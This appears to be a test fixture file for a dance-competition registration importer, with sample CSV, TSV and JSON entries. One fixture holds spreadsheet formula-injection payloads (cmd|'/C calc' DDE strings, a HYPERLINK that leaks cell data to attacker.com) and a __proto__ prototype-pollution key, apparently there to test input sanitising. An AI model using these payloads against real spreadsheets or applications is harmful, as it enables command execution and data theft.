/**
 * Fixtures de prueba estandarizadas para el Centro de Importación de Registros (UX-007).
 */

export const FIXTURE_MODO_SALSA_TSV = `Nombre\tCategoría\tModalidad\tAcademia
Camilo y Valeria\tSalsa Parejas\tOn1 Profesional\tCali Salsa Club
Andrés Solista\tSalsa Solistas\tMasculino Élite\tBailarines del Valle
Laura & Mateo\tSalsa Parejas\tCabaret Profesional\tRumba Viva
Grupo Son Callejero\tSalsa Grupos\tTimba Abierta\tEscuela Rítmica`;

export const FIXTURE_DANCESPORT_CSV = `Dorsal,Atleta / Pareja,Categoría,Modalidad,Club / Procedencia
101,"Julian Gomez & Sofia Mora",Danza Deportiva,Standard Adulto,Bogotá Dance Club
102,"Mateo Rios & Valentina Paz",Danza Deportiva,Latino Adulto,Medellín Sport
103,"Carlos Andrade & Maria Diaz",Danza Deportiva,Standard Adulto,Cali Dance Academy
104,"Daniel Restrepo",Danza Deportiva,Solista Single Dance,Valle Dance Club`;

export const FIXTURE_SEMICOLON_CSV = `Dorsal;Nombre del Artista;Categoría;Modalidad;Academia
201;Laura Restrepo;Urbano;Solista Femenino;Step Up
202;Felipe Gómez;Urbano;Solista Masculino;Flow Dance
203;Sara & Daniel;Urbano;Dúo Mixto;Urban Crew`;

export const FIXTURE_QUOTES_WITH_COMMAS_CSV = `Dorsal,Nombre,Categoría,Modalidad,Academia
301,"Restrepo, Camila",Danza Urbana,Solista Femenino,"Urban Flow, Sede Cali"
302,"Mendoza, Valentina",Danza Urbana,Solista Femenino,"Step Up Studio, Bogotá"
303,"Carlos & Elena",Salsa & Ritmos Latinos,Pareja On1,"Sabor Latino Company, Medellín"`;

export const FIXTURE_DUPLICATES_CSV = `Dorsal,Nombre,Categoría,Modalidad,Academia
401,Pareja Uno,Urbano,Dúo,Paso Firme
402,Pareja Dos,Urbano,Dúo,Paso Firme
401,Pareja Tres Con Dorsal Repetido,Urbano,Dúo,Paso Firme`;

export const FIXTURE_INTRA_NAME_DUPLICATES_CSV = `Nombre,Categoría,Modalidad,Academia
Camilo y Valeria,Salsa Parejas,On1 Profesional,Cali Salsa Club
Laura & Mateo,Salsa Parejas,On1 Profesional,Rumba Viva
Camilo y Valeria,Salsa Parejas,On1 Profesional,Cali Salsa Club`;

export const FIXTURE_BANNER_ROW_CSV = `CAMPEONATO NACIONAL DE DANZA 2026 - CALI - VALLE DEL CAUCA,,,,
PLANILLA OFICIAL DE INSCRIPCIÓN Y ACREDITACIÓN,,,,
Dorsal,Nombre del Artista / Grupo,Categoría,Modalidad,Academia
501,Diana Marcela,Contemporáneo,Solista,Compañía Vuelo
502,Carlos Julio,Contemporáneo,Solista,Danza Libre`;

export const FIXTURE_MALICIOUS_INJECTION_CSV = `Dorsal,Nombre,Categoría,Modalidad,Academia
601,=cmd|'/C calc'!A0,General,Solista,Academia 1
602,+HYPERLINK("http://attacker.com/leak?d="&A1),General,Solista,Academia 2
603,-2+3+cmd|'/C calc'!A0,General,Solista,Academia 3
604,@SUM(1+1)*cmd|'/C calc'!A0,General,Solista,Academia 4
__proto__,Ataque Prototype,General,Solista,Hacker Inc`;

export const FIXTURE_STRUCTURED_JSON = JSON.stringify([
  {
    bibNumber: '701',
    name: 'Andrés & Sofía',
    category: 'Bachata Tradicional',
    modality: 'Pareja Pro',
    studio: 'Sensual Dance',
  },
  {
    bibNumber: '702',
    name: 'Mateo & Valentina',
    category: 'Bachata Tradicional',
    modality: 'Pareja Pro',
    studio: 'Bachata Club',
  },
]);

export const FIXTURE_HIERARCHICAL_JSON = JSON.stringify({
  categories: [
    {
      name: 'Folclor Colombiano',
      modalities: [
        {
          name: 'Cumbia Tradicional',
          dancers: [
            { name: 'Grupo Raíces', studioOrCountry: 'Ballet Folclórico' },
            { name: 'Herencia Viva', studioOrCountry: 'Danzas del Litoral' },
          ],
        },
      ],
    },
  ],
});
